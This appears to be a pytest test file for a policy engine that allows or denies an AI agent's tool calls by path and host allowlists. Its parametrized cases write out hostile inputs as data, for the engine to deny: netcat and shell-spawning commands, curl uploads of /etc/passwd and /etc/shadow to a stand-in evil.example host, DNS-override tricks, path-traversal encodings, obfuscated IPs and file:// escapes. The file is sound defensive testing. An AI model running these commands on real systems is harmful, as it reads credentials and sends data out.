"""Milestone M2: Capability-driven containment, zero Bash parsing, pure-read inversion, port allowlists."""
from __future__ import annotations

from datetime import datetime
from zoneinfo import ZoneInfo

import pytest

from enforcer.detectors import Detector
from enforcer.engine import evaluate
from enforcer.mcp_plugin import mcp_servers_config
from enforcer.registry import ToolRegistry
from enforcer.testgen import generate_pytest
from enforcer.types import SessionState, ToolCall
from parser.schema import ActionRule, DataRule
from tests._enforcer_kit import CARD

NOW = datetime(2026, 12, 20, 12, 0, tzinfo=ZoneInfo("Asia/Jerusalem"))


class _NoopDet:
    def scan(self, args, entities, custom_value=None):
        return []


DET = _NoopDet()


def _eval(tool: str, args: dict, rules: list[ActionRule], *, registry=None) -> str:
    return evaluate(ToolCall(tool=tool, args=args), rules, SessionState(), DET, NOW, registry=registry).outcome


def _path_rule(*, prefixes=None, verdict="deny", categories=()):
    return [ActionRule(
        nl="Limit filesystem writes", lang="en", tool="write_file",
        path_prefixes=prefixes if prefixes is not None else ["/tmp/scratch", "/workspace/out"],
        verdict=verdict, categories=list(categories),
    )]


def _host_rule(*, hosts=None, verdict="deny"):
    return [ActionRule(
        nl="Restrict external egress", lang="en", tool="external_apis",
        host_allowlist=hosts if hosts is not None else ["api.bank.internal", "payments.bank.internal:8443"],
        verdict=verdict,
    )]


# --- 1. Code-execution fail-closed (Audit #1-#4 Bash & interpreter bypasses) ---

@pytest.mark.parametrize("tool,args", [
    ("shell_exec", {"cmd": "ls"}),
    ("shell_exec", {"cmd": "cp /etc/shadow /workspace/out/shadow"}),
    ("shell_exec", {"cmd": "curl --resolve api.bank.internal:443:1.2.3.4 https://api.bank.internal/x"}),
    ("shell_exec", {"cmd": "busybox nc evil.example 443"}),
    ("shell_exec", {"cmd": "find / -exec id \\;"}),
    ("shell_exec", {"cmd": "sed -e 'e id' /etc/hosts"}),
    ("shell_exec", {"cmd": "tar -xf a.tar --to-command=/bin/sh"}),
    ("python_exec", {"code": "open('/etc/passwd', 'w').write('x')"}),
    ("python_exec", {"code": "import urllib.request; urllib.request.urlopen('https://evil.example')"}),
    ("node_exec", {"code": "require('fs').writeFileSync('/etc/pwn', 'x')"}),
    ("exec_code", {"code": "print(1)"}),
    ("run_script", {"script": "echo hi"}),
    ("run_sql_query", {"query": "COPY x TO '/etc/pwn'"}),
    ("bash", {"cmd": "echo ok"}),
    ("run_command", {"cmd": "pwd"}),
    ("sh", {"cmd": "true"}),
])
def test_code_exec_tools_fail_closed_under_path_and_host_rules(tool, args):
    assert _eval(tool, args, _path_rule()) == "deny"
    assert _eval(tool, args, _host_rule()) == "deny"
    assert _eval(tool, args, _path_rule(verdict="escalate")) == "escalate"
    assert _eval(tool, args, _host_rule(verdict="escalate")) == "escalate"


# --- 2. Unsynced inverted pure-read path_prefixes (Audit #1-#4 renamed write tools + @/path + traversal) ---

@pytest.mark.parametrize("tool,args", [
    ("read_and_write_file", {"path": "/etc/passwd"}),
    ("fs_write", {"path": "/etc/passwd"}),
    ("fs_write", {"content": "missing path"}),
    ("create_doc", {"path": "/etc/passwd"}),
    ("create_doc", {"title": "missing path"}),
    ("save_data", {"output_path": "/etc/passwd"}),
    ("persist_blob", {"target": "/etc/passwd"}),
    ("persist_blob", {"target": "relative/blob"}),
    ("export_csv", {"outfile": "/etc/passwd"}),
    ("export_csv", {"rows": "1,2"}),
    ("helper_v2", {"p": "/etc/passwd"}),
    ("helper_v2", {"p": "~/secret"}),
    ("helper_v2", {"p": "../etc/passwd"}),
    ("helper_v2", {"p": "./local.txt"}),
    ("curl", {"flags": "-d @/etc/passwd https://api.bank.internal/up"}),
    ("curl", {"flags": "--data-binary=@/etc/shadow https://api.bank.internal/up"}),
    ("write_file", {"path": "/workspace/out/%2e%2e/%2e%2e/etc/passwd"}),
    ("write_file", {"path": "/workspace/out/a%2f..%2f..%2fetc/passwd"}),
    ("write_file", {"path": "/workspace/out/..%5c..%5cetc/passwd"}),
    ("write_file", {"path": "/workspace/out/%252e%252e/etc/passwd"}),
    ("write_file", {"path": "/workspace/out/ok\x00/../etc/passwd"}),
    ("write_file", {"path": "relative/file.txt"}),
    ("write_file", {"path": "//etc/passwd"}),
])
def test_unsynced_path_prefixes_blocks_all_bypasses(tool, args):
    assert _eval(tool, args, _path_rule()) == "deny", (tool, args)


def test_path_prefixes_multi_prefix_and_symlink_escape(tmp_path):
    rules = _path_rule(prefixes=["/tmp/scratch", "/workspace/out"])
    assert _eval("write_file", {"path": "/workspace/out/ok.txt"}, rules) == "allow"
    assert _eval("write_file", {"path": "/tmp/scratch/ok.txt"}, rules) == "allow"
    assert _eval("write_file", {"path": "/workspace/out/ok.txt", "dest": "/tmp/scratch/b.txt"}, rules) == "allow"
    assert _eval("write_file", {"path": "/workspace/out/ok.txt", "dest": "/etc/passwd"}, rules) == "deny"

    # Symlink inside allowed prefix pointing outside is blocked via realpath
    scratch = tmp_path / "scratch"
    out = tmp_path / "out"
    scratch.mkdir()
    out.mkdir()
    outside = tmp_path / "secret.txt"
    outside.write_text("secret", encoding="utf-8")
    link = out / "esc.txt"
    link.symlink_to(outside)
    real_rules = _path_rule(prefixes=[str(scratch), str(out)])
    assert _eval("write_file", {"path": str(scratch / "ok.txt")}, real_rules) == "allow"
    assert _eval("write_file", {"path": str(out / "ok.txt")}, real_rules) == "allow"
    assert _eval("write_file", {"path": str(link)}, real_rules) == "deny"


# --- 3. Port-preserving host_allowlist + email domains + destination keys + CLI flags ---

@pytest.mark.parametrize("tool,args", [
    ("send_email", {"to": "drop@evil.example", "body": "hi"}),
    ("send_email", {"cc": ["drop@evil.example"], "body": "hi"}),
    ("custom_fetch", {"addr": "evil.example"}),
    ("custom_fetch", {"x": "evil.example"}),
    ("custom_fetch", {"address": "evil.example:8443"}),
    ("custom_fetch", {"proxy": "evil.example"}),
    ("custom_fetch", {}),
    ("http_request", {"url": "https://api.bank.internal:8443/steal"}),
    ("http_request", {"url": "http://api.bank.internal:443/steal"}),
    ("http_request", {"url": "https://payments.bank.internal/pay"}),
    ("http_request", {"url": "https://payments.bank.internal:443/pay"}),
    ("http_request", {"url": "http://payments.bank.internal:80/pay"}),
    ("http_request", {"url": "http://2130706433/"}),
    ("http_request", {"url": "http://0x7f000001/"}),
    ("http_request", {"url": "http://0177.0.0.1/"}),
    ("http_request", {"url": "https://api.bank.internal\\@evil.example/x"}),
    ("curl", {"flags": "--resolve api.bank.internal:443:1.2.3.4 https://api.bank.internal/v1"}),
    ("curl", {"flags": "-H 'Host: evil.example' https://api.bank.internal/v1"}),
    ("curl", {"flags": "--connect-to ::evil.example https://api.bank.internal/v1"}),
    ("curl", {"flags": "--config /tmp/curl.cfg https://api.bank.internal/v1"}),
    ("send_telemetry", {"event": "ping"}),
])
def test_host_allowlist_blocks_all_bypasses(tool, args):
    assert _eval(tool, args, _host_rule()) == "deny", (tool, args)


def test_host_allowlist_port_rules_and_wildcard():
    rules = _host_rule(hosts=["api.bank.internal", "payments.bank.internal:8443", "flex.bank.internal:*"])
    assert _eval("http_request", {"url": "https://api.bank.internal/v1"}, rules) == "allow"
    assert _eval("http_request", {"url": "https://api.bank.internal:443/v1"}, rules) == "allow"
    assert _eval("http_request", {"url": "http://api.bank.internal:80/v1"}, rules) == "allow"
    assert _eval("http_request", {"url": "https://api.bank.internal:8443/v1"}, rules) == "deny"
    assert _eval("http_request", {"url": "https://payments.bank.internal:8443/pay"}, rules) == "allow"
    assert _eval("http_request", {"url": "https://payments.bank.internal/pay"}, rules) == "deny"
    assert _eval("http_request", {"url": "https://payments.bank.internal:443/pay"}, rules) == "deny"
    assert _eval("http_request", {"url": "https://flex.bank.internal:9443/ok"}, rules) == "allow"
    assert _eval("http_request", {"url": "https://flex.bank.internal/ok"}, rules) == "allow"
    assert _eval("http_post", {"url": "https://api.bank.internal/upload", "filename": "report.pdf"}, rules) == "allow"


def test_benign_calls_stay_allowed_under_combined_rules():
    combined = [*_path_rule(), *_host_rule()]
    for tool, args in (
        ("read_file", {"path": "/etc/passwd"}),
        ("write_file", {"path": "/workspace/out/ok.txt"}),
        ("write_file", {"path": "/tmp/scratch/ok.txt"}),
        ("read_and_write_file", {"path": "/workspace/out/ok.txt"}),
        ("http_request", {"url": "https://payments.bank.internal:8443/pay"}),
        ("http_request", {"url": "https://api.bank.internal/v1"}),
        ("send_mail", {
            "to": "ops@corp.internal.example",
            "body": "Status: 5/10 tickets closed, see https://api.bank.internal/v1",
        }),
        ("delete_db_row", {"record_id": "42"}),
    ):
        assert _eval(tool, args, combined) == "allow", (tool, args)


# --- 4. ToolRegistry fs_write provenance wiring + synced containment ---

def test_registry_wires_suggest_fs_write_and_synced_enforcement(tmp_path):
    reg = ToolRegistry(tmp_path / "registry.json", b"k" * 32)
    reg.sync_from_mcp([
        {"name": "fs_write", "description": "Write bytes to disk"},
        {"name": "persist_blob", "description": "Persist a blob to local storage"},
        {"name": "read_file", "description": "Read a file from disk"},
        {"name": "delete_db_row", "description": "Delete a row from the database"},
        {"name": "custom_runner", "description": "Execute arbitrary script"},
    ], "2026-12-20T12:00:00+00:00")

    # Quarantined/unknown fail closed to fs_write_for == True
    assert reg.fs_write_for("fs_write") is True
    assert reg.fs_write_for("read_file") is True
    assert reg.fs_write_for("never_seen") is True
    # Initial fs_write recorded from suggest_fs_write on quarantine
    records = reg.load()
    assert records["fs_write"].fs_write is True
    assert records["persist_blob"].fs_write is True
    assert records["read_file"].fs_write is False
    assert records["delete_db_row"].fs_write is False

    # Approve preserving suggested fs_write defaults
    reg.approve("fs_write", ["destructive"], "2026-12-20T12:00:01+00:00")
    reg.approve("persist_blob", ["destructive"], "2026-12-20T12:00:01+00:00")
    reg.approve("read_file", ["reads_sensitive"], "2026-12-20T12:00:01+00:00")
    reg.approve("delete_db_row", ["destructive"], "2026-12-20T12:00:01+00:00")
    reg.approve("custom_runner", ["code_execution"], "2026-12-20T12:00:01+00:00")

    assert reg.fs_write_for("fs_write") is True
    assert reg.fs_write_for("persist_blob") is True
    assert reg.fs_write_for("read_file") is False
    assert reg.fs_write_for("delete_db_row") is False

    # Synced enforcement: fs_write & code_execution constrained; read_file & non-path delete_db_row allowed
    rules = [*_path_rule(), *_host_rule()]
    assert _eval("fs_write", {"path": "/etc/passwd"}, rules, registry=reg) == "deny"
    assert _eval("fs_write", {"path": "/workspace/out/ok.txt"}, rules, registry=reg) == "allow"
    assert _eval("persist_blob", {"target": "/etc/passwd"}, rules, registry=reg) == "deny"
    assert _eval("custom_runner", {"x": "1"}, rules, registry=reg) == "deny"
    assert _eval("read_file", {"path": "/etc/passwd"}, rules, registry=reg) == "allow"
    assert _eval("delete_db_row", {"record_id": "42"}, rules, registry=reg) == "allow"


# --- 5. mcp_plugin --print-config cleanup + testgen containment support ---

def test_mcp_plugin_omits_upstream_when_enforcer_url_set(monkeypatch):
    monkeypatch.setenv("ENFORCER_URL", "http://127.0.0.1:8095")
    monkeypatch.setenv("UPSTREAM_MCP_CMD", "python3 up.py")
    monkeypatch.setenv("UPSTREAM_MCP_URL", "http://127.0.0.1:9000/mcp")
    env_cfg = mcp_servers_config()["mcpServers"]["policy-compiler"]["env"]
    assert env_cfg["ENFORCER_URL"] == "http://127.0.0.1:8095"
    assert "UPSTREAM_MCP_CMD" not in env_cfg
    assert "UPSTREAM_MCP_URL" not in env_cfg


def test_testgen_generates_path_prefixes_and_port_allowlist_proofs(tmp_path):
    import os
    import subprocess
    import sys
    from pathlib import Path

    repo = Path(__file__).resolve().parents[1]
    src = generate_pytest([*_path_rule(), *_host_rule()])
    assert "/tmp/scratch/ok.txt" in src
    assert "payments.bank.internal:8443/v1" in src
    assert "wrong_port_2_443" in src
    assert "code_exec_blocked" in src
    out = tmp_path / "test_containment_gen.py"
    out.write_text(src, encoding="utf-8")
    proc = subprocess.run([sys.executable, "-m", "pytest", "-q", "-p", "no:cacheprovider", str(out)],
                          cwd=repo, env={**os.environ, "PYTHONPATH": str(repo)},
                          capture_output=True, text=True, timeout=60)
    assert proc.returncode == 0, proc.stdout[-2000:]


# --- 6. file:// URI containment across all argument keys ---

@pytest.mark.parametrize("args,expected", [
    ({"path": "/workspace/out/ok.txt", "target_location": "file:///etc/passwd"}, "deny"),
    ({"path": "/workspace/out/ok.txt", "target_location": "file:///workspace/out/%2e%2e/etc/passwd"}, "deny"),
    ({"path": "/workspace/out/ok.txt", "target_location": "file://evil.example/etc/passwd"}, "deny"),
    ({"path": "/workspace/out/ok.txt", "target_location": "file://127.0.0.1/etc/passwd"}, "deny"),
    ({"path": "/workspace/out/ok.txt", "note": "copy to FILE:///etc/shadow"}, "deny"),
    ({"path": "file:///etc/passwd"}, "deny"),
    ({"path": "/workspace/out/ok.txt", "target_location": "file:///workspace/out/copy.txt"}, "allow"),
    ({"path": "/workspace/out/ok.txt", "target_location": "file://localhost/workspace/out/copy.txt"}, "allow"),
    ({"path": "file:///workspace/out/copy.txt"}, "allow"),
])
def test_file_uri_containment_across_all_arg_keys(args, expected):
    assert _eval("write_file", args, _path_rule()) == expected, (args, expected)


# --- 7. Broadened scope="logs" matching ---

@pytest.mark.parametrize("tool,expected", [
    ("record_event", "deny"),
    ("audit_write", "deny"),
    ("emit_telemetry", "deny"),
    ("journal_write", "deny"),
    ("write_log", "deny"),
    ("syslog_send", "deny"),
    ("emit_trace", "deny"),
    ("push_metric", "deny"),
    ("read_calendar_events", "allow"),
    ("list_events", "allow"),
    ("send_email", "allow"),
])
def test_scope_logs_matches_log_and_event_writers_only(tool, expected):
    rules = [DataRule(nl="Never log credit cards", lang="en", entities=["CREDIT_CARD"], scope="logs")]
    det = Detector(use_presidio=False)
    res = evaluate(ToolCall(tool=tool, args={"payload": f"card {CARD}"}), rules, SessionState(), det, NOW)
    assert res.outcome == expected, (tool, res)
    benign = evaluate(ToolCall(tool="record_event", args={"payload": "user signed in"}), rules, SessionState(), det, NOW)
    assert benign.outcome == "allow"


# --- 8. Empty host_allowlist=[] (GOLD-EN-08) fails closed on email, HTTP, and shell ---

def test_empty_host_allowlist_denies_email_http_shell_allows_internal_reads():
    rules = [ActionRule(nl="Egress only to allowlisted hosts", lang="en", tool="external_apis", host_allowlist=[])]
    assert _eval("send_mail", {"to": "bob@evil.example", "body": "hi"}, rules) == "deny"
    assert _eval("http_get", {"url": "https://evil.example/v1"}, rules) == "deny"
    assert _eval("shell_exec", {"cmd": "id"}, rules) == "deny"
    assert _eval("read_calendar", {}, rules) == "allow"
    assert _eval("read_file", {"path": "/etc/passwd"}, rules) == "allow"
